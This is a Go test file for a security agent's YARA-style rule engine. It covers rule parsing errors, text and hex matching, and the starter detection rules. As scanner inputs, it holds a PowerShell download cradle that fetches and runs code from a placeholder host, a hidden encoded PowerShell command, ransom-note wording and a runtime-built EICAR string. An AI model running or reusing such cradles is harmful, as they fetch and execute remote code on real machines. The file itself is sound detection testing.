package prevent

import (
	"errors"
	"os"
	"path/filepath"
	"sort"
	"strings"
	"testing"

	"github.com/securityiq/agent/internal/events"
)

// eicar builds the EICAR test string at runtime so no source file contains it.
func eicar() []byte {
	return []byte(`X5O!P%@AP[4\PZX54(P^)7CC)7}$` + "EICAR-STANDARD-ANTIVIRUS-" + `TEST-FILE!$H+H*`)
}

func mustCompile(t testing.TB, src string) *RuleSet {
	t.Helper()
	rs, err := CompileRules(RuleSource{Name: "test.yar", Text: src})
	if err != nil {
		t.Fatalf("compile: %v", err)
	}
	return rs
}

func matchedNames(ms []Match) []string {
	var out []string
	for _, m := range ms {
		out = append(out, m.Rule.Name)
	}
	sort.Strings(out)
	return out
}

func TestParseGoodRules(t *testing.T) {
	good := []string{
		`rule a { condition: true }`,
		`rule a : t1 t2 { meta: x = "y" n = 5 neg = -3 b = true strings: $s = "ab" condition: $s }`,
		`rule a { strings: $h = { 4D 5A ?? 00 [4] 50 45 [2-8] 00 00 } condition: $h }`,
		`rule a { strings: $h = { 4D 5A // comment
		  /* block */ 90 } condition: $h }`,
		`rule a { strings: $a = "ab" wide nocase ascii $b = "cd" condition: not $a or ($b and filesize <= 10KB) }`,
		`rule a { strings: $a1 = "ab" $a2 = "cd" $b = "ef" condition: 2 of ($a*, $b) and none of ($b) or all of them }`,
		`rule a { strings: $x = "a\"b\\c\x41\n" condition: any of them } rule b { condition: filesize > 0x10 and filesize != 3MB }`,
		"/* header */\nrule a\n{\n\tcondition:\n\t\tfalse\n}\n",
	}
	for i, src := range good {
		if _, err := CompileRules(RuleSource{Name: "good.yar", Text: src}); err != nil {
			t.Errorf("good[%d]: %v", i, err)
		}
	}
}

func TestParseBadRules(t *testing.T) {
	bad := []struct {
		src, want string
	}{
		{`rule { condition: true }`, "expected identifier (rule name)"},
		{`rule and { condition: true }`, "reserved keyword"},
		{`rule a { strings: $a = "ab" }`, "has no condition section"},
		{`rule a { condition: true`, "to close rule"},
		{`rule a { condition: $b }`, "undefined string $b"},
		{`rule a { strings: $a = "ab" $b = "cd" condition: $a }`, "$b in rule \"a\" is not used"},
		{`rule a { strings: $a = "ab" $a = "cd" condition: all of them }`, "duplicate string identifier $a"},
		{`rule a { condition: true } rule a { condition: false }`, "duplicate rule name"},
		{`import "cuckoo" rule a { condition: true }`, "module \"cuckoo\" is not supported"},
		{`rule a { condition: pe.is_pe } import "pe"`, "used but not imported"},
		{`include "x.yar" rule a { condition: true }`, "'include' is not supported"},
		{`private rule a { condition: true }`, "'private' rules are not supported"},
		{`rule a { strings: $a = /abc/ condition: $a }`, "regular expressions are not supported"},
		{`rule a { strings: $a = "ab" fullword condition: $a }`, "modifier \"fullword\" is not supported"},
		{`rule a { strings: $a = "ab" bogus condition: $a }`, "unknown string modifier"},
		{`rule a { strings: $a = "ab" nocase nocase condition: $a }`, "duplicate modifier"},
		{`rule a { strings: $a = "unterminated condition: $a }`, "unterminated text string"},
		{`rule a { strings: $a = "\q" condition: $a }`, "unknown escape"},
		{`rule a { strings: $a = "a" condition: $a }`, "too short"},
		{`rule a { strings: $h = { 4D 5? } condition: $h }`, "nibble wildcards"},
		{`rule a { strings: $h = { 4D ( 5A | 90 ) } condition: $h }`, "alternatives"},
		{`rule a { strings: $h = { 4D 5A [2-] 90 } condition: $h }`, "unbounded jumps"},
		{`rule a { strings: $h = { [2] 4D 5A } condition: $h }`, "cannot start the string"},
		{`rule a { strings: $h = { 4D 5A [2] } condition: $h }`, "cannot end the string"},
		{`rule a { strings: $h = { ?? 4D 5A } condition: $h }`, "cannot start with a wildcard"},
		{`rule a { strings: $h = { 4D ?? 5A } condition: $h }`, "consecutive non-wildcard bytes"},
		{`rule a { strings: $h = { 4D 5 } condition: $h }`, "hex string $h"},
		{`rule a { strings: $h = { 4D 5A [9-2] 90 90 } condition: $h }`, "max below min"},
		{`rule a { strings: $h = { 4D 5A [99999] 90 90 } condition: $h }`, "exceeds the maximum"},
		{`rule a { strings: $h = { 4D 5A } wide condition: $h }`, "not allowed on hex string"},
		{`rule a { strings: $a = "ab" condition: #a > 2 }`, "string counts"},
		{`rule a { strings: $a = "ab" condition: $a at 0 }`, "expected"},
		{`rule a { strings: $a = "ab" condition: 3 of them }`, "can never match"},
		{`rule a { condition: any of them }`, "has no strings"},
		{`rule a { strings: $a = "ab" condition: ($a }`, "to close '('"},
		{`rule a { strings: $a = "ab" condition: $a and }`, "unexpected"},
		{`rule a { strings: $a = "ab" condition: filesize $a }`, "comparison operator"},
		{`rule a { strings: $a = "ab" condition: $x* or $a }`, "only allowed inside an 'of' set"},
		{`rule a { strings: $a = "ab" condition: any of ($z*) }`, "matches no string"},
		{`rule a { meta: severity = "urgent" condition: true }`, "meta severity"},
		{`rule a { meta: mitre_technique = "T59" condition: true }`, "must look like T1059"},
		{`rule a { condition: true } /* open`, "unterminated block comment"},
		{`rule a { condition: filesize < 10GB }`, "only KB and MB"},
		{`rule a { condition: 5 }`, "bare number"},
		{`rule a { strings: condition: true }`, "'strings:' section is empty"},
		{`rule a { condition: true meta: x = 1 }`, "expected '}'"},
		{`rule a { strings: $a = "ab" meta: x = 1 condition: $a }`, "out of order"},
		{``, "contains no rules"},
	}
	for _, tc := range bad {
		_, err := CompileRules(RuleSource{Name: "bad.yar", Text: tc.src})
		if err == nil {
			t.Errorf("%q: expected error containing %q, got none", tc.src, tc.want)
			continue
		}
		if !strings.Contains(err.Error(), tc.want) {
			t.Errorf("%q: error %q does not contain %q", tc.src, err, tc.want)
		}
	}
}

func TestSyntaxErrorPosition(t *testing.T) {
	_, err := CompileRules(RuleSource{Name: "pos.yar", Text: "rule a {\n  strings:\n    $a = \"ab\"\n  condition:\n    $a and $zz\n}"})
	var se *SyntaxError
	if !errors.As(err, &se) {
		t.Fatalf("want *SyntaxError, got %T %v", err, err)
	}
	if se.Source != "pos.yar" || se.Line != 5 || se.Col != 12 {
		t.Fatalf("position = %s:%d:%d, want pos.yar:5:12 (%v)", se.Source, se.Line, se.Col, err)
	}
}

func TestMatchText(t *testing.T) {
	rs := mustCompile(t, `
rule plain { strings: $a = "Hello" condition: $a }
rule ci    { strings: $a = "hello" nocase condition: $a }
rule w16   { strings: $a = "Hello" wide condition: $a }
rule both  { strings: $a = "Hello" wide ascii condition: $a }
rule widenocase { strings: $a = "HELLO" wide nocase condition: $a }
rule long  { strings: $a = "0123456789abcdefghijklmnopqrstuvwxyz" condition: $a }
`)
	cases := []struct {
		name string
		buf  []byte
		want []string
	}{
		{"ascii exact", []byte("xx Hello yy"), []string{"both", "ci", "plain"}},
		{"ascii other case", []byte("xx hElLo yy"), []string{"ci"}},
		{"wide", []byte("x" + "H\x00e\x00l\x00l\x00o\x00"), []string{"both", "w16", "widenocase"}},
		{"wide lower", []byte("h\x00e\x00l\x00l\x00o\x00"), []string{"widenocase"}},
		{"none", []byte("Hell o"), nil},
		{"long verified past atom", []byte("--0123456789abcdefghijklmnopqrstuvwxyz--"), []string{"long"}},
		{"long atom only", []byte("--0123456789abcdefXXXX"), nil},
		{"at start and end", []byte("Hello"), []string{"both", "ci", "plain"}},
		{"empty", nil, nil},
	}
	for _, tc := range cases {
		got := matchedNames(rs.Scan(tc.buf, int64(len(tc.buf))))
		if strings.Join(got, ",") != strings.Join(tc.want, ",") {
			t.Errorf("%s: got %v want %v", tc.name, got, tc.want)
		}
	}
}

func TestMatchHex(t *testing.T) {
	rs := mustCompile(t, `
rule mz   { strings: $h = { 4D 5A ?? 00 } condition: $h }
rule jump { strings: $h = { AA BB [2] CC DD } condition: $h }
rule rng  { strings: $h = { AA BB [1-3] CC DD ?? EE FF } condition: $h }
rule back { strings: $h = { 01 [0-2] 02 03 04 05 06 07 } condition: $h }
rule hexcase { strings: $h = { 41 42 43 } condition: $h }
`)
	cases := []struct {
		name string
		buf  []byte
		want []string
	}{
		{"wildcard", []byte{0, 'M', 'Z', 0x90, 0}, []string{"mz"}},
		{"wildcard fail", []byte{'M', 'Z', 0x90, 1}, nil},
		{"exact jump", []byte{0xAA, 0xBB, 1, 2, 0xCC, 0xDD}, []string{"jump"}},
		{"jump too short", []byte{0xAA, 0xBB, 1, 0xCC, 0xDD}, nil},
		{"range low", []byte{0xAA, 0xBB, 9, 0xCC, 0xDD, 0, 0xEE, 0xFF}, []string{"rng"}},
		{"range high", []byte{0xAA, 0xBB, 9, 9, 9, 0xCC, 0xDD, 0, 0xEE, 0xFF}, []string{"rng"}},
		{"range over", []byte{0xAA, 0xBB, 9, 9, 9, 9, 0xCC, 0xDD, 0, 0xEE, 0xFF}, nil},
		{"backward jump", []byte{1, 9, 9, 2, 3, 4, 5, 6, 7}, []string{"back"}},
		{"backward zero", []byte{1, 2, 3, 4, 5, 6, 7}, []string{"back"}},
		{"backward missing", []byte{9, 2, 3, 4, 5, 6, 7}, nil},
		{"hex is case sensitive", []byte("abc"), nil},
		{"hex exact", []byte("ABC"), []string{"hexcase"}},
		{"truncated at end", []byte{0xAA, 0xBB, 1, 2, 0xCC}, nil},
	}
	for _, tc := range cases {
		got := matchedNames(rs.Scan(tc.buf, int64(len(tc.buf))))
		if strings.Join(got, ",") != strings.Join(tc.want, ",") {
			t.Errorf("%s: got %v want %v", tc.name, got, tc.want)
		}
	}
}

func TestConditions(t *testing.T) {
	rs := mustCompile(t, `
rule c_any  { strings: $a = "aa1" $b = "bb2" $c = "cc3" condition: any of them }
rule c_all  { strings: $a = "aa1" $b = "bb2" $c = "cc3" condition: all of them }
rule c_two  { strings: $a = "aa1" $b = "bb2" $c = "cc3" condition: 2 of them }
rule c_none { strings: $a = "aa1" $b = "bb2" condition: none of them }
rule c_and  { strings: $a = "aa1" $b = "bb2" condition: $a and $b }
rule c_or   { strings: $a = "aa1" $b = "bb2" condition: $a or $b }
rule c_not  { strings: $a = "aa1" condition: not $a }
rule c_prec { strings: $a = "aa1" $b = "bb2" $c = "cc3" condition: $a or $b and $c }
rule c_par  { strings: $a = "aa1" $b = "bb2" $c = "cc3" condition: ($a or $b) and $c }
rule c_size { condition: filesize < 1KB }
rule c_big  { condition: filesize >= 1MB }
rule c_set  { strings: $x1 = "aa1" $x2 = "bb2" $y = "cc3" condition: all of ($x*) and not $y }
`)
	check := func(buf string, size int64, want ...string) {
		t.Helper()
		got := matchedNames(rs.Scan([]byte(buf), size))
		sort.Strings(want)
		if strings.Join(got, ",") != strings.Join(want, ",") {
			t.Errorf("%q size %d: got %v want %v", buf, size, got, want)
		}
	}
	check("", 10, "c_none", "c_not", "c_size")
	check("aa1", 10, "c_any", "c_or", "c_prec", "c_size")
	check("aa1 bb2", 10, "c_any", "c_two", "c_and", "c_or", "c_prec", "c_size", "c_set")
	check("bb2 cc3", 10, "c_any", "c_two", "c_or", "c_not", "c_prec", "c_par", "c_size")
	check("aa1 bb2 cc3", 2<<20, "c_any", "c_all", "c_two", "c_and", "c_or", "c_prec", "c_par", "c_big")
}

func TestMatchesReportStringsAndMeta(t *testing.T) {
	rs := mustCompile(t, `rule m { meta: description = "d" severity = "CRITICAL" mitre = "T1486" mitre_tactic = "impact" ref = 3
	strings: $a = "foo1" $b = "bar2" condition: any of them }`)
	ms := rs.Scan([]byte("xx bar2 yy"), 10)
	if len(ms) != 1 {
		t.Fatalf("matches = %v", ms)
	}
	m := ms[0]
	if m.Rule.Severity != events.SevCritical || m.Rule.Technique != "T1486" || m.Rule.Tactic != "impact" || m.Rule.Description != "d" {
		t.Fatalf("rule info = %+v", m.Rule)
	}
	if len(m.Strings) != 1 || m.Strings[0] != "$b" {
		t.Fatalf("strings = %v", m.Strings)
	}
	if m.Rule.Meta["ref"] != int64(3) {
		t.Fatalf("meta = %v", m.Rule.Meta)
	}
}

func TestOverlappingAtoms(t *testing.T) {
	// Atoms that are suffixes of each other exercise failure-link outputs.
	rs := mustCompile(t, `
rule r1 { strings: $a = "abcd" condition: $a }
rule r2 { strings: $a = "bcd" condition: $a }
rule r3 { strings: $a = "cd" condition: $a }
rule r4 { strings: $a = "xabcdy" condition: $a }
`)
	got := matchedNames(rs.Scan([]byte("zzabcd"), 6))
	if strings.Join(got, ",") != "r1,r2,r3" {
		t.Fatalf("got %v", got)
	}
	got = matchedNames(rs.Scan([]byte("xabcdy"), 6))
	if strings.Join(got, ",") != "r1,r2,r3,r4" {
		t.Fatalf("got %v", got)
	}
}

func starterSources(t testing.TB) []RuleSource {
	t.Helper()
	files, err := filepath.Glob("../../../rules/yara/*.yar")
	if err != nil || len(files) == 0 {
		t.Fatalf("starter rules not found: %v", err)
	}
	var srcs []RuleSource
	for _, f := range files {
		b, err := os.ReadFile(f)
		if err != nil {
			t.Fatal(err)
		}
		srcs = append(srcs, RuleSource{Name: filepath.Base(f), Text: string(b)})
	}
	return append(srcs, RuleSource{Name: "test_marker.yar", Text: testMarkerRule})
}

// sample is the "malicious" file content the file-based tests write. It is
// a harmless marker rather than EICAR because real-time antivirus (Windows
// Defender) deletes an EICAR file the moment it is written, which would make
// these tests fail on any normal Windows PC. EICAR detection itself is
// covered in memory by TestStarterRules.
func sample() []byte {
	return []byte("SecurityIQ test sample: " + "SIQ-TEST-MALWARE-" + "MARKER-7F3A2C\n")
}

// testMarkerRule matches sample(). It exists only in tests.
const testMarkerRule = `rule SIQ_Test_Marker : test
{
    meta:
        description = "SecurityIQ test marker (tests only)"
        severity = "high"
    strings:
        $m = "SIQ-TEST-MALWARE-MARKER-7F3A2C"
    condition:
        $m and filesize < 256
}`

func TestStarterRules(t *testing.T) {
	rs, err := CompileRules(starterSources(t)...)
	if err != nil {
		t.Fatalf("starter rules do not compile: %v", err)
	}
	e := eicar()
	cases := []struct {
		name string
		buf  []byte
		want []string
	}{
		{"eicar", e, []string{"SIQ_EICAR_Test_File"}},
		{"eicar trailing newline", append(append([]byte(nil), e...), '\r', '\n'), []string{"SIQ_EICAR_Test_File"}},
		{"eicar half", e[:30], nil},
		{"cradle", []byte(`powershell -c "IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a')"`), []string{"SIQ_PowerShell_Download_Cradle"}},
		{"cradle wide", utf16(`iex (new-object net.webclient).downloadstring('x')`), []string{"SIQ_PowerShell_Download_Cradle"}},
		{"download only", []byte(`Invoke-WebRequest -Uri https://example.invalid -OutFile a.zip`), nil},
		{"encoded hidden", []byte(`powershell.exe -nop -w hidden -enc SQBFAFgA`), []string{"SIQ_PowerShell_Encoded_Hidden"}},
		{"ransom note", []byte("YOUR FILES HAVE BEEN ENCRYPTED!\nTo decrypt your files buy the decryption key with Bitcoin via Tor Browser."), []string{"SIQ_Ransom_Note_Phrases", "SIQ_Ransom_Note_Weak"}},
		{"benign mention", []byte("We discussed bitcoin and private key management at the meetup."), nil},
	}
	for _, tc := range cases {
		got := matchedNames(rs.Scan(tc.buf, int64(len(tc.buf))))
		sort.Strings(tc.want)
		if strings.Join(got, ",") != strings.Join(tc.want, ",") {
			t.Errorf("%s: got %v want %v", tc.name, got, tc.want)
		}
	}
	// EICAR embedded in a large file must not match: the rule requires the
	// test file itself (filesize < 256).
	big := append(make([]byte, 4096), e...)
	if got := matchedNames(rs.Scan(big, int64(len(big)))); len(got) != 0 {
		t.Errorf("eicar in large file: got %v", got)
	}
}

func utf16(s string) []byte {
	var b []byte
	for i := 0; i < len(s); i++ {
		b = append(b, s[i], 0)
	}
	return b
}

func TestStarterRulesHaveNoFullEICAR(t *testing.T) {
	for _, s := range starterSources(t) {
		if strings.Contains(s.Text, string(eicar())) {
			t.Errorf("%s contains the full EICAR string; split it", s.Name)
		}
	}
}

func TestVerifyStepBound(t *testing.T) {
	// Many wide jumps with no possible match must finish promptly.
	rs := mustCompile(t, `rule j { strings: $h = { AA AA [0-4000] BB [0-4000] CC [0-4000] DD DD } condition: $h }`)
	buf := make([]byte, 64<<10)
	for i := 0; i < len(buf); i += 2 {
		buf[i], buf[i+1] = 0xAA, 0xAA
	}
	if got := rs.Scan(buf, int64(len(buf))); len(got) != 0 {
		t.Fatalf("unexpected match %v", got)
	}
}
